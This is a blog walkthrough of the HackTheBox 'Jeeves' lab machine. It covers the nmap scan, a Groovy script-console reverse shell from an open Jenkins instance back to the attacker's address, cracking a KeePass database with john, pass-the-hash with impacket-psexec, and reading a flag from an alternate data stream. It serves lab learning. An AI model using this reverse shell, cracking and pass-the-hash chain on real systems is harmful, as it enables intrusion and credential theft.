---
title: "Hackthebox Jeeves Walkthrough"
description: "Hackthebox Jeeves Walkthrough"
date: 2026-11-17 17:33:23 +0530
categories: [Walkthrough]
tags: [hackthebox,Jeeves,Walkthrough,Windows]
image :
    path : /assets/img/jeeves/banner.png
---

- Jeeves is a Windows Medium Level Machine . an unauthenticated Jenkins instance gives script-console RCE for the foothold , a KeePass database in the user's documents holds an admin hash , and i pass that hash for root , where the flag is tucked in an alternate data stream .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap .

```
$ nmap -sC -sV -p- 10.129.228.112 --min-rate=5000 -oN jeeves.nmap

80/tcp    open  http         Microsoft IIS/10.0
135/tcp   open  msrpc
445/tcp   open  microsoft-ds
50000/tcp open  http         Jetty 9.4.z-SNAPSHOT
```

- port 80 is a static "Ask Jeeves" search page , but the Jetty server on `50000` is the lead . fuzzing it finds `/askjeeves` , which is an open Jenkins instance with no authentication at all .

![](/assets/img/jeeves/20251110100837.png)
![](/assets/img/jeeves/20251110100844.png)
![](/assets/img/jeeves/20251110105221.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- open Jenkins means the Groovy script console under `/script` , which runs arbitrary code as the service user . i paste in a Java reverse shell .

![](/assets/img/jeeves/20251110104738.png)
![](/assets/img/jeeves/20251110105217.png)
![](/assets/img/jeeves/20251110105414.png)

```
String host="10.10.14.19"; int port=8443; String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start(); ...
```

- the shell comes back as `kohsuke` and the user flag is on his desktop .

```
C:\Users\Administrator\.jenkins> whoami
jeeves\kohsuke
C:\Users\kohsuke\Desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- enumerating kohsuke's home i find `Documents\CEH.kdbx` , a KeePass database . i copy it back to my box over an SMB share and crack the master password .

![](/assets/img/jeeves/20251110115659.png)

```
$ keepass2john CEH.kdbx >> CEHhash.txt
$ john CEHhash.txt --wordlist=rockyou.txt
moonshine1       (CEH)
```

- opening the database with `moonshine1` reveals several entries , including an NTLM hash for the local administrator .

![](/assets/img/jeeves/20251110115841.png)

```
administrator:aad3b435b51404eeaad3b435b51404ee:e0fb1fb85756c24235ff238cbe81fe00
```

- i don't even need to crack it , i pass the hash straight to psexec .

```
$ impacket-psexec administrator@10.129.228.112 -hashes :e0fb1fb85756c24235ff238cbe81fe00
C:\Windows\system32> whoami
nt authority\system
```

- on the Administrator desktop there's only `hm.txt` which says "the flag is elsewhere , look deeper" . the real flag is hidden in an NTFS alternate data stream on that file .

```
C:\Users\Administrator\Desktop> dir /R
       36 hm.txt
       34 hm.txt:root.txt:$DATA
C:\Users\Administrator\Desktop> powershell Get-Content -Path hm.txt -Stream root.txt
```

- Jeeves done . open Jenkins is always worth checking for the script console , a KeePass vault gave the admin hash , pass-the-hash for root , and a cheeky alternate data stream hid the final flag .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
